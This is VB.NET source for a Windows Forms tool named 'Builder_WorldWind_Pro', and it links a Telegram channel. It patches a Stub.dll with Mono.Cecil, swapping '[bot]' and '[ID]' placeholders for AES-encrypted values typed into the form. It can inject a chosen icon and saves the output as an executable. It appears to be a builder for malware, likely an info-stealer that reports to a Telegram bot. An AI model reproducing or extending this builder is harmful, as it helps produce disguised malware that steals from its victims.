Imports Mono.Cecil
Imports Mono.Cecil.Cil
Imports System.IO
Imports System
Imports System.Collections
Imports System.Collections.Generic
Imports System.ComponentModel
Imports System.Diagnostics
Imports System.Drawing
Imports System.Linq
Imports System.Runtime.CompilerServices
Imports System.Security.Cryptography
Imports System.Security.Cryptography.X509Certificates
Imports System.Text
Imports System.Windows.Forms
Imports Builder_WorldWind_Pro.Server.Algorithm
Public Class Form1
    'https://t.me/clean_tools_net
    Dim ic = Nothing
    Dim randomString As String = "VIfxfqryUTyZUBGDCBAvbYVYIsexIM7Z"
    Dim aes As Aes256 = New Aes256(randomString)
    Private Sub Button1_Click(sender As Object, e As EventArgs) Handles Button1.Click
        If Not File.Exists((Application.StartupPath & "\Stub.dll")) Then
            Interaction.MsgBox("Stub not found", MsgBoxStyle.ApplicationModal, Nothing)
        Else
            Dim definition As AssemblyDefinition = AssemblyDefinition.ReadAssembly((Application.StartupPath & "\Stub.dll"))
            Dim definition2 As ModuleDefinition
            For Each definition2 In definition.Modules
                Dim definition3 As TypeDefinition
                For Each definition3 In definition2.Types
                    Dim definition4 As MethodDefinition
                    For Each definition4 In definition3.Methods
                        If (definition4.IsConstructor AndAlso definition4.HasBody) Then
                            Dim enumerator As IEnumerator(Of Instruction)
                            Try
                                enumerator = definition4.Body.Instructions.GetEnumerator
                                Do While enumerator.MoveNext
                                    Dim current As Instruction = enumerator.Current
                                    If ((current.OpCode.Code = Code.Ldstr) And (Not current.Operand Is Nothing)) Then

                                        Dim str As String = current.Operand.ToString
                                        If (str = "[bot]") Then
                                            current.Operand = aes.Encrypt(Me.TextBox1.Text)
                                        Else
                                            If (str = "[ID]") Then
                                                current.Operand = aes.Encrypt(Me.TextBox2.Text)
                                                Continue Do
                                            End If
                                        End If
                                    End If
                                Loop
                            Finally
                                enumerator.Dispose()
                            End Try
                        End If
                    Next

                Next
            Next

            Dim dialog As New SaveFileDialog With { _
            .FileName = ExeName.Text & Me.exe.Text, _
                .Filter = "EXE|*.exe" _
            }
            If Me.Icon.Checked Then
                Ico.InjectIcon(dialog.FileName, Me.ic)
            End If
            If (dialog.ShowDialog = DialogResult.OK) Then
                definition.Write(dialog.FileName)
                Interaction.MsgBox(dialog.FileName, MsgBoxStyle.ApplicationModal, "Done :)")
            End If
            dialog = Nothing
        End If
    End Sub
    Private Sub Icon_CheckedChanged(sender As Object, e As EventArgs) Handles Icon.CheckedChanged
        If Me.Icon.Checked Then
            Dim dialog As New OpenFileDialog
            dialog.Filter = "Icon|*.ico"
            dialog.Title = "Choose Icon"
            dialog.FileName = ""
            If (dialog.ShowDialog = DialogResult.OK) Then
                Me.ic = dialog.FileName
                Me.PictureBox2.Image = Image.FromFile(Me.ic)
            End If
        Else
            Me.PictureBox2.Image = Nothing
        End If
    End Sub
    Private Sub LinkLabel1_LinkClicked(sender As Object, e As LinkLabelLinkClickedEventArgs) Handles LinkLabel1.LinkClicked
        Process.Start("https://t.me/clean_tools_net")
    End Sub
End Class
